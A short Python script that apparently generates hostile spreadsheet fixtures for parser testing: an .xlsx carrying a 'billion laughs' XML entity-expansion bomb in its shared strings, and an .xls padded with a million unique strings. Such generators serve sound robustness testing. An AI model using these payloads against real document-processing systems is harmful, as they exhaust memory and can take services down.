import sys; sys.path.insert(0, ".")
from hostile import *
import xlwt, os
d = sys.argv[1]
# billion laughs in sharedStrings.xml
ents = '<!ENTITY a0 "AAAAAAAAAA">' + "".join(f'<!ENTITY a{i} "{("&a%d;" % (i-1))*10}">' for i in range(1, 10))
ss = (f'<?xml version="1.0"?><!DOCTYPE sst [{ents}]><sst xmlns="{NS}"><si><t>h</t></si><si><t>&a9;</t></si></sst>').encode()
write_xlsx(f"{d}/laughs.xlsx", sheet([[0], [1]]), ss)
# xls SST table of 1M unique strings
wb = xlwt.Workbook(); ws = wb.add_sheet("S")
ws.write(0, 0, "h"); ws.write(1, 0, 1)
for i in range(1_000_000):
    wb.add_str(format(i, "x"))
wb.save(f"{d}/sst_table_1m.xls")
print(os.path.getsize(f"{d}/laughs.xlsx"), os.path.getsize(f"{d}/sst_table_1m.xls"))
